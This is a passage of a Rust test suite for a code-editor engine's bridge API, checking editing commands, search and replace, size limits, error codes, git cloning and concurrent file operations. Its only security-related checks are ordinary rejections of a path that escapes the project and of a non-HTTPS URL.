        "url": "https://127.0.0.1:9/repo.git",
        "parent": parent.path().to_str().unwrap(),
        "name": "p",
    }));
    assert_eq!(out.status, OK);
    let state = wait_clone(out.json()["clone"].as_u64().unwrap());
    assert_eq!(state["phase"], "failed");
    assert!(fs::read_dir(parent.path()).unwrap().next().is_none());
}

fn caret_json(line: u32, col: u32) -> Value {
    json!({"anchor": {"line": line, "col": col}, "head": {"line": line, "col": col}})
}

#[test]
fn command_rejects_unknown_fields() {
    let _s = serial();
    let p = Project::new(&[("a.rs", "ab\n")]);
    let (buffer, rev) = p.open("a.rs");
    let bad = [
        json!({"buffer": buffer, "revision": rev, "selections": [caret_json(0, 1)],
               "command": "newLine", "extra": 1}),
        json!({"buffer": buffer, "revision": rev,
               "selections": [{"anchor": {"line": 0, "col": 1}, "head": {"line": 0, "col": 1}, "x": 1}],
               "command": "newLine"}),
        json!({"buffer": buffer, "revision": rev,
               "selections": [{"anchor": {"line": 0, "col": 1, "z": 0}, "head": {"line": 0, "col": 1}}],
               "command": "newLine"}),
        json!({"buffer": buffer, "revision": rev, "selections": [caret_json(0, 1)],
               "command": {"insert": {"text": "x", "y": 1}}}),
        json!({"buffer": buffer, "revision": rev, "selections": [caret_json(0, 1)], "command": "fly"}),
        json!({"buffer": buffer, "revision": rev, "selections": [caret_json(0, 1)]}),
        json!({"buffer": buffer, "selections": [caret_json(0, 1)], "command": "newLine"}),
        json!({"buffer": buffer, "revision": rev, "selections": [caret_json(0, 1)],
               "command": {"insert": {}}}),
    ];
    for input in bad {
        let out = send(COMMAND, p.id, rev, input.clone());
        assert_eq!(out.status, INVALID, "{input}");
    }
    assert_eq!(call(COMMAND, p.id, rev, b"{not json").status, INVALID);
    assert_eq!(p.text(buffer), ["ab", ""]);
    // The same request without the unknown field is accepted.
    let good = json!({"buffer": buffer, "revision": rev, "selections": [caret_json(0, 1)],
                      "command": {"insert": {"text": "x"}}});
    assert_eq!(send(COMMAND, p.id, rev, good).status, OK);
    assert_eq!(p.text(buffer), ["axb", ""]);
}

#[test]
fn command_takes_bar_pairs_and_tabs() {
    let _s = serial();
    let p = Project::new(&[("a.rs", "ab\n")]);
    let (buffer, _) = p.open("a.rs");
    // The keyboard bar's pair and tab commands: the pair goes in whole before a letter, the caret inside.
    let out = send(
        COMMAND,
        p.id,
        0,
        json!({"buffer": buffer, "revision": 0, "selections": [caret_json(0, 0)],
               "command": {"insertPair": {"open": "(", "close": ")"}}}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["selections"], json!([caret_json(0, 1)]));
    assert_eq!(p.text(buffer), ["()ab", ""]);
    let out = send(
        COMMAND,
        p.id,
        1,
        json!({"buffer": buffer, "revision": 1, "selections": [caret_json(0, 0)], "command": "insertTab"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.revision, 2);
    let empty = send(
        COMMAND,
        p.id,
        2,
        json!({"buffer": buffer, "revision": 2, "selections": [caret_json(0, 0)],
               "command": {"insertPair": {"open": "", "close": ")"}}}),
    );
    assert_eq!(empty.status, INVALID);
    assert_eq!(p.text(buffer), ["    ()ab", ""]);
}

#[test]
fn command_returns_selections_json() {
    let _s = serial();
    let long = "x".repeat(70 << 10);
    let p = Project::new(&[("a.rs", "ab\n"), ("long.txt", long.as_str())]);
    let (buffer, rev) = p.open("a.rs");
    assert_eq!(rev, 0);
    // The JSON revision is the one checked; se_call's revision argument is ignored here.
    let out = send(
        COMMAND,
        p.id,
        99,
        json!({"buffer": buffer, "revision": 0, "selections": [caret_json(0, 1)],
               "command": {"insert": {"text": "x"}}}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.revision, 1);
    assert_eq!(
        out.json(),
        json!({"revision": 1, "selections": [caret_json(0, 2)],
               "changed": {"first": 0, "removed": 1, "inserted": 1}})
    );
    assert_eq!(p.text(buffer), ["axb", ""]);
    // A selection-only command changes nothing and says so.
    let out = send(
        COMMAND,
        p.id,
        1,
        json!({"buffer": buffer, "revision": 1, "selections": [caret_json(0, 0)],
               "command": "selectAll"}),
    );
    assert_eq!(out.status, OK);
    assert_eq!(
        out.json(),
        json!({"revision": 1, "changed": null, "selections": [
            {"anchor": {"line": 0, "col": 0}, "head": {"line": 1, "col": 0}}]})
    );
    // A stale JSON revision is SE_STALE even when the argument is current.
    let stale = send(
        COMMAND,
        p.id,
        1,
        json!({"buffer": buffer, "revision": 0, "selections": [caret_json(0, 0)],
               "command": "deleteForward"}),
    );
    assert_eq!(stale.status, STALE);
    assert_eq!(stale.revision, 1);
    let unknown = send(
        COMMAND,
        p.id,
        0,
        json!({"buffer": 999_999, "revision": 0, "selections": [caret_json(0, 0)],
               "command": "newLine"}),
    );
    assert_eq!(unknown.status, HANDLE);
    let split = send(
        COMMAND,
        p.id,
        0,
        json!({"buffer": buffer, "revision": 1, "selections": [caret_json(5, 0)],
               "command": "newLine"}),
    );
    assert_eq!(split.status, INVALID);
    let many: Vec<Value> = (0..1001).map(|_| caret_json(0, 0)).collect();
    let limit = send(
        COMMAND,
        p.id,
        0,
        json!({"buffer": buffer, "revision": 1, "selections": many, "command": "newLine"}),
    );
    assert_eq!(limit.status, LIMIT);
    // Read-only buffers refuse commands.
    let (ro, ro_rev) = p.open("long.txt");
    let refused = send(
        COMMAND,
        p.id,
        0,
        json!({"buffer": ro, "revision": ro_rev, "selections": [caret_json(0, 0)],
               "command": {"insert": {"text": "y"}}}),
    );
    assert_eq!(refused.status, INVALID);
    assert_eq!(p.text(buffer), ["axb", ""]);
}

#[test]
fn find_requires_buffer() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\ntwo\n")]);
    let (buffer, rev) = p.open("a.txt");
    let edit = json!({"buffer": buffer, "edits": [insert((1, 0), "needle ")]});
    assert_eq!(send(EDIT, p.id, rev, edit).status, OK);
    let missing = send(FIND, p.id, 0, json!({"query": {"pattern": "needle"}}));
    assert_eq!(missing.status, INVALID);
    let unknown = send(
        FIND,
        p.id,
        0,
        json!({"buffer": 999_999, "query": {"pattern": "needle"}}),
    );
    assert_eq!(unknown.status, HANDLE);
    let extra = send(
        FIND,
        p.id,
        0,
        json!({"buffer": buffer, "query": {"pattern": "needle"}, "x": 1}),
    );
    assert_eq!(extra.status, INVALID);
    let empty = send(
        FIND,
        p.id,
        0,
        json!({"buffer": buffer, "query": {"pattern": ""}}),
    );
    assert_eq!(empty.status, INVALID);
    // Unsaved text is searched.
    let out = send(
        FIND,
        p.id,
        0,
        json!({"buffer": buffer, "query": {"pattern": "NEEDLE"}}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.revision, 1);
    assert_eq!(
        out.json(),
        json!({"matches": [{"start": {"line": 1, "col": 0}, "end": {"line": 1, "col": 6}}],
               "truncated": false})
    );
    assert_eq!(p.search("needle")["matches"], json!([]));
}

#[test]
fn edits_and_commands_cannot_make_lines_past_64_kib() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "ab\ncd\n")]);
    let (buffer, rev) = p.open("a.txt");
    let long = "x".repeat(64 << 10);
    let edit = json!({"buffer": buffer, "edits": [insert((0, 1), &long)]});
    let out = send(EDIT, p.id, rev, edit);
    assert_eq!(out.status, LIMIT, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.revision, rev);
    let command = json!({"buffer": buffer, "revision": rev, "selections": [caret_json(1, 1)],
                         "command": {"insert": {"text": long}}});
    let out = send(COMMAND, p.id, rev, command);
    assert_eq!(out.status, LIMIT, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.revision, rev);
    // Text times selections over 8 MiB is refused too.
    let lines = "x\n".repeat(1000);
    fs::write(p.root().join("b.txt"), &lines).unwrap();
    let (b, b_rev) = p.open("b.txt");
    let carets: Vec<Value> = (0..1000).map(|l| caret_json(l, 0)).collect();
    let big = "y".repeat(9 << 10);
    let command = json!({"buffer": b, "revision": b_rev, "selections": carets,
                         "command": {"insert": {"text": big}}});
    assert_eq!(send(COMMAND, p.id, b_rev, command).status, LIMIT);
    assert_eq!(p.text(buffer), ["ab", "cd", ""]);
}

#[test]
fn find_files_ranks_and_limits() {
    let _s = serial();
    let p = Project::new(&[
        (".gitignore", "build/\n"),
        ("README.md", "x"),
        ("src/readme_notes.txt", "x"),
        ("build/readme.md", "x"),
    ]);
    let out = send(FIND_FILES, p.id, 0, json!({"query": "readme", "limit": 10}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.revision, 0);
    let rows = out.json();
    let rows = rows.as_array().unwrap();
    assert_eq!(rows.len(), 2);
    assert_eq!(rows[0]["path"], "README.md");
    assert_eq!(rows[0]["hits"], json!([0, 1, 2, 3, 4, 5]));
    assert!(rows[0]["score"].as_u64().unwrap() > rows[1]["score"].as_u64().unwrap());
    for limit in [0, 201] {
        let bad = send(
            FIND_FILES,
            p.id,
            0,
            json!({"query": "readme", "limit": limit}),
        );
        assert_eq!(bad.status, INVALID, "{limit}");
    }
    let missing = send(FIND_FILES, p.id, 0, json!({"query": "readme"}));
    assert_eq!(missing.status, INVALID);
    let extra = send(
        FIND_FILES,
        p.id,
        0,
        json!({"query": "a", "limit": 1, "x": 1}),
    );
    assert_eq!(extra.status, INVALID);
    let none = send(FIND_FILES, p.id, 0, json!({"query": "qqqq", "limit": 5}));
    assert_eq!(none.json(), json!([]));
    // Input past 16 KiB is refused before it is parsed.
    let long = "a".repeat(17 << 10);
    let big = send(FIND_FILES, p.id, 0, json!({"query": long, "limit": 1}));
    assert_eq!(big.status, INVALID);
}

#[test]
fn find_and_search_take_a_replacement() {
    let _s = serial();
    let p = Project::new(&[
        ("a.txt", "x fetchNotes(fetchTask)\n"),
        ("b.txt", "😀fetchAll\n"),
    ]);
    let (buffer, _) = p.open("a.txt");
    let regex = json!({"pattern": "fetch(\\w+)", "regex": true});
    let out = send(
        FIND,
        p.id,
        0,
        json!({"buffer": buffer, "query": regex, "replacement": "load$1"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(
        out.json()["matches"],
        json!([
            {"start": {"line": 0, "col": 2}, "end": {"line": 0, "col": 12}, "replacement": "loadNotes"},
            {"start": {"line": 0, "col": 13}, "end": {"line": 0, "col": 22}, "replacement": "loadTask"}
        ])
    );
    // Without one, matches carry no replacement, as before.
    let out = send(FIND, p.id, 0, json!({"buffer": buffer, "query": regex}));
    assert!(out.json()["matches"][0].get("replacement").is_none());
    let out = send(
        SEARCH,
        p.id,
        0,
        json!({"query": regex, "replacement": "load$1"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let matches = out.json()["matches"].clone();
    assert_eq!(matches.as_array().unwrap().len(), 3);
    assert_eq!(matches[0]["replacement"], json!("loadNotes"));
    assert_eq!(matches[1]["replacement"], json!("loadTask"));
    assert_eq!(matches[2]["path"], json!("b.txt"));
    assert_eq!(matches[2]["start"], json!(2));
    assert_eq!(matches[2]["replacement"], json!("loadAll"));
    let bad = send(SEARCH, p.id, 0, json!({"query": regex, "replacement": 1}));
    assert_eq!(bad.status, INVALID);
}

/// Every failure is `{"code":…,"message":…}`: a stable code to test, and the text as before.
#[test]
fn failures_carry_a_stable_code() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "a\n"), ("bin.dat", "\0\0\0")]);
    let (buffer, _) = p.open("a.txt");
    let (binary, _) = p.open("bin.dat");
    let failure = |out: Out| -> (u32, String, String) {
        let v = out.json();
        (
            out.status,
            v["code"].as_str().unwrap().to_string(),
            v["message"].as_str().unwrap().to_string(),
        )
    };
    let cases = [
        (
            send(
                SEARCH,
                p.id,
                0,
                json!({"query": {"pattern": "a", "include": ["a[b"]}}),
            ),
            INVALID,
            "badGlob",
            "invalid: pattern a[b",
        ),
        (
            send(
                SEARCH,
                p.id,
                0,
                json!({"query": {"pattern": "(", "regex": true}}),
            ),
            INVALID,
            "badPattern",
            "invalid: regex parse error",
        ),
        (
            send(CREATE, p.id, 0, json!({"path": "a.txt"})),
            INVALID,
            "exists",
            "invalid: already exists",
        ),
        (
            send(OPEN_FILE, p.id, 0, json!({"path": "../x"})),
            INVALID,
            "escapes",
            "invalid: path escapes the project",
        ),
        (
            send(OPEN_FILE, p.id, 0, json!({"path": ""})),
            INVALID,
            "badPath",
            "invalid: empty or malformed path",
        ),
        (
            send(UNDO, p.id, 0, json!({"buffer": buffer})),
            INVALID,
            "nothingToUndo",
            "invalid: nothing to undo",
        ),
        (
            send(REDO, p.id, 0, json!({"buffer": buffer})),
            INVALID,
            "nothingToRedo",
            "invalid: nothing to redo",
        ),
        (
            send(UNDO, p.id, 0, json!({"buffer": binary})),
            INVALID,
            "binary",
            "invalid: buffer is binary",
        ),
        (
            send(UNDO, p.id, 7, json!({"buffer": buffer})),
            STALE,
            "stale",
            "stale revision",
        ),
        (
            send(INFO, p.id, 0, json!({"buffer": 999_999})),
            HANDLE,
            "noBuffer",
            "no buffer 999999",
        ),
        (
            send(INFO, p.id, 0, json!({"buffer": buffer, "x": 1})),
            INVALID,
            "badRequest",
            "invalid: unknown field",
        ),
        (
            send(
                REPLACE_ALL,
                p.id,
                0,
                json!({"query": {"pattern": "a"}, "replacement": "b", "files": ["bin.dat"]}),
            ),
            INVALID,
            "binary",
            "invalid: bin.dat is not editable text",
        ),
        (
            send(CLONE_POLL, 0, 0, json!({"clone": 999_999})),
            HANDLE,
            "noClone",
            "no clone 999999",
        ),
        (
            send(
                CLONE_START,
                0,
                0,
                json!({"url": "http://x/y", "parent": p.root(), "name": "n"}),
            ),
            INVALID,
            "badUrl",
            "invalid: only https://",
        ),
    ];
    for (out, status, code, prefix) in cases {
        let (got_status, got_code, message) = failure(out);
        assert_eq!((got_status, got_code.as_str()), (status, code), "{message}");
        assert!(message.starts_with(prefix), "{code}: {message}");
    }
}

/// A real HTTPS clone through `se_call`, with the bridge's libgit2 setup (on Android, the
/// system's trusted roots). Network only: skipped unless `CODE_NETWORK_TESTS` is set; run on
/// the Android emulator by cross-compiling this test.
#[test]
fn clone_real_https_through_the_bridge() {
    if std::env::var_os("CODE_NETWORK_TESTS").is_none() {
        println!("clone_real_https_through_the_bridge skipped: CODE_NETWORK_TESTS is unset");
        return;
    }
    let _s = serial();
    let parent = TempDir::new().unwrap();
    let out = clone_start(json!({
        "url": "https://github.com/chalk/ansi-styles.git",
        "parent": parent.path(),
        "name": "styles",
        "depth": 1,
    }));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let state = wait_clone(out.json()["clone"].as_u64().unwrap());
    assert_eq!(state["phase"], "done", "{state}");
    assert!(parent.path().join("styles/package.json").exists());
}

/// `SE_LINES` with `maxCols`: a longer line comes back cut there (never inside a surrogate
/// pair) with its spans clipped and its full UTF-16 `length`; shorter lines are whole and have
/// no `length`. `count` is at most 2000 (more: SE_LIMIT), and every answer names the scopes.
#[test]
fn lines_cut_long_lines_cap_count_and_always_name_scopes() {
    let _s = serial();
    let p = Project::new(&[("a.rs", "let value = 1;\nab😀cd\nfn\n")]);
    let (buffer, _) = p.open("a.rs");
    let lines = |extra: Value| {
        let mut request = json!({"buffer": buffer, "first": 0, "count": 3});
        for (k, v) in extra.as_object().unwrap() {
            request[k] = v.clone();
        }
        send(LINES, p.id, 0, request)
    };
    for _ in 0..2 {
        let out = lines(json!({}));
        assert_eq!(out.status, OK);
        assert!(!out.json()["scopes"].as_array().unwrap().is_empty());
    }
    let out = lines(json!({"maxCols": 3}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let v = out.json();
    let rows = v["lines"].as_array().unwrap();
    assert_eq!(rows[0]["text"], "let");
    assert_eq!(rows[0]["length"], 14);
    assert!(!rows[0]["spans"].as_array().unwrap().is_empty());
    for span in rows[0]["spans"].as_array().unwrap() {
        assert!(span[1].as_u64().unwrap() <= 3, "{span}");
    }
    // Column 3 is inside the emoji: the cut moves back to 2.
    assert_eq!(
        (rows[1]["text"].clone(), rows[1]["length"].clone()),
        (json!("ab"), json!(6))
    );
    assert_eq!(rows[2]["text"], "fn");
    assert!(rows[2].get("length").is_none());
    let too_many = send(
        LINES,
        p.id,
        0,
        json!({"buffer": buffer, "first": 0, "count": 2001}),
    );
    assert_eq!(too_many.status, LIMIT);
    assert_eq!(too_many.json()["code"], "limit");
    let most = send(
        LINES,
        p.id,
        0,
        json!({"buffer": buffer, "first": 0, "count": 2000}),
    );
    assert_eq!(most.status, OK);
}

/// `SE_SEARCH` with `maxMatches` stops there (truncated); 0 or more than 10 000 is SE_INVALID.
#[test]
fn search_takes_a_match_cap() {
    let _s = serial();
    let files: Vec<(String, &str)> = (0..10).map(|i| (format!("f{i}.txt"), "needle\n")).collect();
    let files: Vec<(&str, &str)> = files.iter().map(|(n, t)| (n.as_str(), *t)).collect();
    let p = Project::new(&files);
    let out = send(
        SEARCH,
        p.id,
        0,
        json!({"query": {"pattern": "needle"}, "maxMatches": 3}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(out.json()["matches"].as_array().unwrap().len(), 3);
    assert_eq!(out.json()["truncated"], true);
    let all = send(
        SEARCH,
        p.id,
        0,
        json!({"query": {"pattern": "needle"}, "maxMatches": 10}),
    );
    assert_eq!(all.json()["truncated"], false);
    for bad in [0, 10_001] {
        let out = send(
            SEARCH,
            p.id,
            0,
            json!({"query": {"pattern": "needle"}, "maxMatches": bad}),
        );
        assert_eq!(out.status, INVALID, "{bad}");
    }
}

/// A search's `revision` argument is the host's token for it: `SE_SEARCH_CANCEL` with a token
/// stops only the searches started with it, so a late cancel of a finished search cannot cut the
/// next one. Token 0 (or a cancel with 0) keeps the old meaning: every search of the project.
#[test]
fn search_cancel_by_token_stops_only_that_search() {
    let _s = serial();
    let p = big_project();
    let id = p.id;
    let search = |token: u64| {
        std::thread::spawn(move || {
            send(SEARCH, id, token, json!({"query": {"pattern": "needle"}})).json()
        })
    };
    // Cancels for token 8 while search 7 runs: it is not touched.
    let done = Arc::new(AtomicBool::new(false));
    let canceller = {
        let done = done.clone();
        std::thread::spawn(move || {
            while !done.load(Ordering::Acquire) {
                assert_eq!(raw(SEARCH_CANCEL, id, 8, std::ptr::null(), 0).status, OK);
                std::thread::yield_now();
            }
        })
    };
    let found = search(7).join().unwrap();
    done.store(true, Ordering::Release);
    canceller.join().unwrap();
    assert_eq!(found["truncated"], false);
    assert_eq!(found["matches"].as_array().unwrap().len(), 4000);
    // Cancels for token 9 stop search 9.
    let done = Arc::new(AtomicBool::new(false));
    let canceller = {
        let done = done.clone();
        std::thread::spawn(move || {
            while !done.load(Ordering::Acquire) {
                raw(SEARCH_CANCEL, id, 9, std::ptr::null(), 0);
                std::thread::yield_now();
            }
        })
    };
    let found = search(9).join().unwrap();
    done.store(true, Ordering::Release);
    canceller.join().unwrap();
    assert_eq!(found["truncated"], true);
}

/// `SE_LINES` does a bounded slice of parse work per call: a large file comes back plain and
/// marked `"styled": false` until its tree is ready, hosts ask again, and edits made in
/// between are kept. `budgetMs` sets the slice.
#[test]
fn lines_are_plain_and_marked_until_the_parse_is_done() {
    let _s = serial();
    let source: String = (0..5000)
        .map(|i| format!("fn f{i}(x: u32) -> u32 {{\n    let y = x + {i};\n    y * 2\n}}\n"))
        .collect();
    let p = Project::new(&[("big.rs", &source), ("small.rs", "fn a() {}\n")]);
    let (buffer, rev) = p.open("big.rs");
    let lines = |budget: Value| {
        let mut input = json!({"buffer": buffer, "first": 0, "count": 4});
        if !budget.is_null() {
            input["budgetMs"] = budget;
        }
        let out = send(LINES, p.id, 0, input);
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        out.json()
    };
    let first = lines(json!(0));
    assert_eq!(first["styled"], false);
    assert_eq!(first["lines"][0]["text"], "fn f0(x: u32) -> u32 {");
    for line in first["lines"].as_array().unwrap() {
        assert_eq!(line["styled"], false);
        assert_eq!(line["spans"], json!([]));
    }
    assert!(first["scopes"].as_array().unwrap().len() > 10);
    // Folds wait for the same tree.
    let folds = send(FOLDS, p.id, 0, json!({"buffer": buffer}));
    assert_eq!((folds.status, folds.json()), (OK, json!([])));
    // An edit while the parse is under way.
    let edit = json!({"buffer": buffer, "edits": [insert((0, 0), "// top\n")]});
    assert_eq!(send(EDIT, p.id, rev, edit).status, OK);
    let mut calls = 0;
    let done = loop {
        calls += 1;
        assert!(calls < 100_000, "the parse never finished");
        let answer = lines(json!(0));
        if answer["styled"] == true {
            break answer;
        }
        assert_eq!(answer["lines"][0]["text"], "// top");
        assert_eq!(answer["lines"][0]["spans"], json!([]));
    };
    assert!(calls > 1);
    let scopes = done["scopes"].as_array().unwrap();
    let scope = |line: usize| {
        let index = done["lines"][line]["spans"][0][2].as_u64().unwrap() as usize;
        scopes[index].as_str().unwrap().to_string()
    };
    assert_eq!(done["lines"][0]["text"], "// top");
    assert_eq!(scope(0), "comment");
    assert!(scope(1).starts_with("keyword"));
    for line in done["lines"].as_array().unwrap() {
        assert!(line.get("styled").is_none());
    }
    let folds = send(FOLDS, p.id, 0, json!({"buffer": buffer}));
    assert_eq!(folds.json().as_array().unwrap().len(), 5000);
    // The default slice styles a small file at once; a large budget finishes a large one.
    let (small, _) = p.open("small.rs");
    let out = send(
        LINES,
        p.id,
        0,
        json!({"buffer": small, "first": 0, "count": 1}),
    );
    assert_eq!(out.json()["styled"], true);
    assert!(
        !out.json()["lines"][0]["spans"]
            .as_array()
            .unwrap()
            .is_empty()
    );
    assert_eq!(
        send(CLOSE_FILE, p.id, 0, json!({"buffer": buffer})).status,
        OK
    );
    let (buffer, _) = p.open("big.rs");
    let input = json!({"buffer": buffer, "first": 0, "count": 1, "budgetMs": 2000});
    assert_eq!(send(LINES, p.id, 0, input).json()["styled"], true);
    let input = json!({"buffer": buffer, "first": 0, "count": 1, "budgetMs": 2001});
    let out = send(LINES, p.id, 0, input);
    assert_eq!(out.status, INVALID);
    assert_eq!(out.json()["code"], "badRequest");
}

/// How long a test waits for something that must happen at once before it fails.
const PROMPT: std::time::Duration = std::time::Duration::from_secs(20);

/// A call running on its own thread and held at one of the engine's slow steps (see
/// `senko_code_engine::hooks`), so a test can make other calls while it is in the middle.
struct Held {
    go: std::sync::mpsc::Sender<()>,
    done: std::thread::JoinHandle<Out>,
}

/// Starts `action` on another thread and returns once it has reached `step` (the first time).
fn held_at(step: &'static str, action: u32, project: u64, revision: u64, input: Value) -> Held {
    held_at_nth(step, 1, action, project, revision, input)
}

/// `held_at`, held the `n`th time the call reaches `step`.
fn held_at_nth(
    step: &'static str,
    n: usize,
    action: u32,
    project: u64,
    revision: u64,
    input: Value,
) -> Held {
    let (reached, at_step) = std::sync::mpsc::channel();
    let (go, wait) = std::sync::mpsc::channel::<()>();
    let done = std::thread::spawn(move || {
        let mut times = 0;
        senko_code_engine::hooks::__set_hook(Some(Box::new(move |at| {
            if at == step {
                times += 1;
            }
            if at == step && times == n {
                let _ = reached.send(());
                // Until the test lets go (or gives up and drops its end).
                let _ = wait.recv();
            }
        })));
        let out = send(action, project, revision, input);
        senko_code_engine::hooks::__set_hook(None);
        out
    });
    at_step
        .recv_timeout(PROMPT)
        .unwrap_or_else(|_| panic!("the call never reached {step}"));
    Held { go, done }
}

impl Held {
    fn finish(self) -> Out {
        let _ = self.go.send(());
        self.done.join().unwrap()
    }
}

/// Runs a call that must not wait for anything: a call still stuck after `PROMPT` fails the
/// test instead of hanging it.
fn promptly(action: u32, project: u64, revision: u64, input: Value) -> Out {
    let (answer, got) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let _ = answer.send(send(action, project, revision, input));
    });
    got.recv_timeout(PROMPT)
        .unwrap_or_else(|_| panic!("action {action} waited for a call that was doing slow work"))
}

/// Opening a file reads it with the project free: typing in another file goes on meanwhile.
#[test]
fn a_file_being_read_does_not_hold_the_project() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\n"), ("b.txt", "two\n")]);
    let (b, rev) = p.open("b.txt");
    let opening = held_at("load", OPEN_FILE, p.id, 0, json!({"path": "a.txt"}));
    let edit = json!({"buffer": b, "edits": [insert((0, 0), "x")]});
    assert_eq!(promptly(EDIT, p.id, rev, edit).status, OK);
    let lines = json!({"buffer": b, "first": 0, "count": 1});
    assert_eq!(
        promptly(LINES, p.id, 0, lines).json()["lines"][0]["text"],
        "xtwo"
    );
    // The same file opened by a second call while the first is still reading: one buffer.
    let second = promptly(OPEN_FILE, p.id, 0, json!({"path": "a.txt"}));
    assert_eq!(second.status, OK);
    let first = opening.finish();
    assert_eq!(first.status, OK);
    assert_eq!(first.json()["buffer"], second.json()["buffer"]);
    assert_eq!(first.json()["path"], "a.txt");
    assert_eq!(
        p.text(first.json()["buffer"].as_u64().unwrap()),
        ["one", ""]
    );
}

/// A save writes its file with the project free. An edit made during the write is kept, the
/// save reports the revision it wrote, and the buffer stays unsaved at the newer one. A
/// second save of the buffer waits its turn; a rename of the file is refused meanwhile.
#[test]
fn a_save_being_written_does_not_hold_the_project() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\n")]);
    let (a, rev) = p.open("a.txt");
    let edit = |rev: u64, text: &str| {
        let edit = json!({"buffer": a, "edits": [insert((0, 0), text)], "origin": "senko"});
        let out = promptly(EDIT, p.id, rev, edit);
        assert_eq!(out.status, OK);
        out.revision
    };
    let rev = edit(rev, "1");
    let saving = held_at("save", SAVE, p.id, 0, json!({"buffer": a}));
    let rev = edit(rev, "2");
    let rename = promptly(RENAME, p.id, 0, json!({"from": "a.txt", "to": "c.txt"}));
    assert_eq!(rename.status, INVALID);
    assert_eq!(rename.json()["code"], "busy");
    // A second save, started while the first is writing, waits for it and then writes the
    // text as it is by then. It is known to have started: it signals just before it waits
    // for its turn, which the first save holds until it has recorded its write.
    let project = p.id;
    let (waiting, at_turn) = std::sync::mpsc::channel();
    let second = std::thread::spawn(move || {
        senko_code_engine::hooks::__set_hook(Some(Box::new(move |at| {
            if at == "save-turn" {
                let _ = waiting.send(());
            }
        })));
        let out = send(SAVE, project, 0, json!({"buffer": a}));
        senko_code_engine::hooks::__set_hook(None);
        out
    });
    at_turn
        .recv_timeout(PROMPT)
        .expect("the second save started");
    assert!(!second.is_finished(), "the second save did not wait");
    let saved = saving.finish();
    assert_eq!(saved.status, OK);
    assert_eq!(
        saved.json(),
        json!({"savedRevision": 1, "revision": 2, "dirty": true})
    );
    assert_eq!(saved.revision, rev);
    let second = second.join().unwrap();
    assert_eq!(second.status, OK);
    assert_eq!(
        second.json(),
        json!({"savedRevision": 2, "revision": 2, "dirty": false})
    );
    assert_eq!(p.text(a), ["21one", ""]);
    assert_eq!(fs::read(p.root().join("a.txt")).unwrap(), b"21one\n");
    assert_eq!(
        send(INFO, p.id, 0, json!({"buffer": a})).json()["dirty"],
        false
    );
    // A save that fails still reports the buffer's revision, and frees the file.
    fs::write(p.root().join("a.txt"), "changed elsewhere, longer\n").unwrap();
    let rev = edit(rev, "3");
    let refused = send(SAVE, p.id, 0, json!({"buffer": a}));
    assert_eq!((refused.status, refused.revision), (DISK_CHANGED, rev));
    let rename = send(RENAME, p.id, 0, json!({"from": "a.txt", "to": "c.txt"}));
    assert_eq!(rename.status, OK);
    let forced = send(SAVE, p.id, 0, json!({"buffer": a, "force": true}));
    assert_eq!(forced.json()["dirty"], false);
    assert_eq!(fs::read(p.root().join("c.txt")).unwrap(), b"321one\n");
}

/// A rescan reads its folders with the project free, and a file the engine itself created
/// meanwhile is not reported as a change from outside.
#[test]
fn a_rescan_reading_folders_does_not_hold_the_project() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "one\n")]);
    let dirs = json!({"dirs": [""]});
    assert_eq!(send(RESCAN, p.id, 0, dirs.clone()).json(), json!([]));
    fs::write(p.root().join("outside.txt"), "o").unwrap();
    let scanning = held_at("scan", RESCAN, p.id, 0, dirs.clone());
    let made = promptly(CREATE, p.id, 0, json!({"path": "made.txt"}));
    assert_eq!(made.status, OK);
    let scanned = scanning.finish();
    assert_eq!(scanned.status, OK);
    assert_eq!(
        scanned.json(),
        json!([{"kind": "created", "path": "outside.txt"}])
    );
    assert_eq!(send(RESCAN, p.id, 0, dirs).json(), json!([]));
}

/// In-file find searches one revision's text with the project free; an edit made meanwhile
/// is not in the answer, which says the revision it is for.
#[test]
fn a_find_under_way_does_not_hold_the_project() {
    let _s = serial();
    let p = Project::new(&[("a.txt", "needle one\nneedle two\n")]);
    let (a, rev) = p.open("a.txt");
    let request = json!({"buffer": a, "query": {"pattern": "needle"}});
    let finding = held_at("find", FIND, p.id, 0, request.clone());
    let edit = json!({"buffer": a, "edits": [insert((0, 0), "needle zero\n")]});
    let edited = promptly(EDIT, p.id, rev, edit);
    assert_eq!(edited.status, OK);
    let found = finding.finish();
    assert_eq!((found.status, found.revision), (OK, rev));
    let lines = |v: &Value| -> Vec<u64> {
        v["matches"]
            .as_array()
            .unwrap()
            .iter()
            .map(|m| m["start"]["line"].as_u64().unwrap())
            .collect()
    };
    assert_eq!(lines(&found.json()), [0, 1]);
    let now = send(FIND, p.id, 0, request);
    assert_eq!(now.revision, edited.revision);
    assert_eq!(lines(&now.json()), [0, 1, 2]);
}

/// Polls a search job to its end: every match, whether it ended truncated, and the polls made.
fn poll_to_end(project: u64, search: u64, max: usize) -> (Vec<Value>, bool, usize) {
    let started = std::time::Instant::now();
    let mut matches = Vec::new();
    for polls in 1.. {
        let out = send(
            SEARCH_POLL,
            project,
            0,
            json!({"search": search, "max": max}),
        );
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        let batch = out.json();
